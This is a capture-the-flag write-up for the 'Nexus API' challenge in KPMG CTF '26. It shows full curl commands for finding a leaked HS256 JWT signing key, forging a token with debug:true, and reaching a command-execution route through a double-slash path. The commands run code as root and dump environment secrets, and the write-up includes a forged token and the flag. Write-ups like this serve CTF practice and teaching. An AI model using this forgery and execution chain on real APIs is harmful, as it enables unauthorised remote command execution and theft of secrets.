---
id: "EX-388CD5"
title: "Nexus API"
date: "2026-10-11"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: api
field: api
summary: "A JWT signing secret crossed the API’s trust boundary, undermining the integrity of identity and role claims."
tags: ["jwt","authentication","api"]
status: ended
draft: false
challengeNumber: 3
---

# Nexus API

**Category:** API  
**Flag:** `KPMG_CTF{zQVZAD2hQFTJwOKZFJmjRN1tOp2BpNrA-ZfERPoOveE}`

## Reconnaissance

I first checked `/api/v1`, which returned `{"endpoints":["user","exec"]}`. HTTP redirected to HTTPS, so I used HTTPS for the remaining requests.

```bash
BASE="https://kicyber-80f92b52f0a9-nexusapi-0-0.chals.io"
curl -i "$BASE/api/v1"
curl -s -i "$BASE/docs"
curl -s -i "$BASE/openapi.json"
```

`/docs` exposed Swagger UI, and `/openapi.json` listed the actual routes: signup, login, `/api/v1/user/source`, and `/api/v1/exec/{command}`. It also listed an unusual second route, `/api/v1//exec/{command}`. The documentation said command execution required a JWT containing `debug: true`. This pointed toward testing JWT authentication rather than guessing commands straight away.



## Exposed JWT signing key

The source endpoint was accessible without authentication:

```bash
curl -sS -i "$BASE/api/v1/user/source"
```

It returned:

```json
{"app":"NexusAPI","algorithm":"HS256","signing_key":"y0u_f0und_th3_k3y"}
```

HS256 uses the same secret to sign and verify JWTs. Since the API disclosed that secret, it was possible to modify a token and produce a valid signature.



## Registration and JWT inspection

I registered a normal user and logged in to obtain a legitimate token:

```bash
curl -sS -i -X POST "$BASE/api/v1/user/signup" \
  -H "Content-Type: application/json" \
  -d '{"email":"user@test.com","password":"password123"}'

curl -sS -i -X POST "$BASE/api/v1/user/login" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "username=user@test.com" \
  --data-urlencode "password=password123"
```

Signup returned `201 Created`, and login returned an `access_token`. Decoding its payload showed:

```json
{"sub":"user@test.com","guid":"075a075d-c3ad-4f14-8b77-a11a9ac29926","debug":false,"exp":1791778643}
```



## JWT forgery and command execution

I changed only the JWT's `debug` claim from `false` to `true` and re-signed the modified header and payload using HMAC-SHA256 with the exposed key (`y0u_f0und_th3_k3y`). I kept the original user identity, GUID, and expiration. The resulting token had a valid signature and `debug:true`.

The normal `/api/v1/exec` path had earlier returned `403`. I used the double-slash route discovered in OpenAPI and `--path-as-is` to preserve that path exactly:

```bash
FORGED_JWT="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyQHRlc3QuY29tIiwiZ3VpZCI6IjA3NWEwNzVkLWMzYWQtNGYxNC04Yjc3LWExMWE5YWMyOTkyNiIsImRlYnVnIjp0cnVlLCJleHAiOjE3OTE3Nzg2NDN9.iSb1ePrR6qfd2ueQ14ScMPXfuk3pMlLj3sqKjUuPcUE"
curl --path-as-is -i \
  "$BASE/api/v1//exec/id" \
  -H "Authorization: Bearer $FORGED_JWT"
```

Response:

```json
{"output":"uid=0(root) gid=0(root) groups=0(root)"}
```

This confirmed that the forged JWT was accepted and commands ran as **root**. The double-slash route worked. I did not separately test `/api/v1/exec/id` with the forged JWT, so a reverse-proxy bypass was not conclusively established.



## Flag retrieval

I used the same endpoint to inspect the container. `pwd` returned `/app`; `/root` had no obvious flag file. I then checked environment variables, since CTF containers sometimes store flags there.

```bash
curl --path-as-is -s \
  "$BASE/api/v1//exec/printenv" \
  -H "Authorization: Bearer $FORGED_JWT"
```

The output contained:

```text
JWT_SECRET=y0u_f0und_th3_k3y
FLAG=KPMG_CTF{zQVZAD2hQFTJwOKZFJmjRN1tOp2BpNrA-ZfERPoOveE}
```



## Conclusion

The main issue was **public exposure of the HS256 JWT signing key**. I used it to forge a token with `debug:true`, accessed the command-execution route using the double-slash path, and ran commands as root. Finally, `printenv` revealed the flag in the `FLAG` environment variable.

![Pasted image 20261011095312](/experiments/vault-kpmg-api-3-nexusapi/Pasted%20image%2020261011095312.png)


KPMG_CTF{zQVZAD2hQFTJwOKZFJmjRN1tOp2BpNrA-ZfERPoOveE}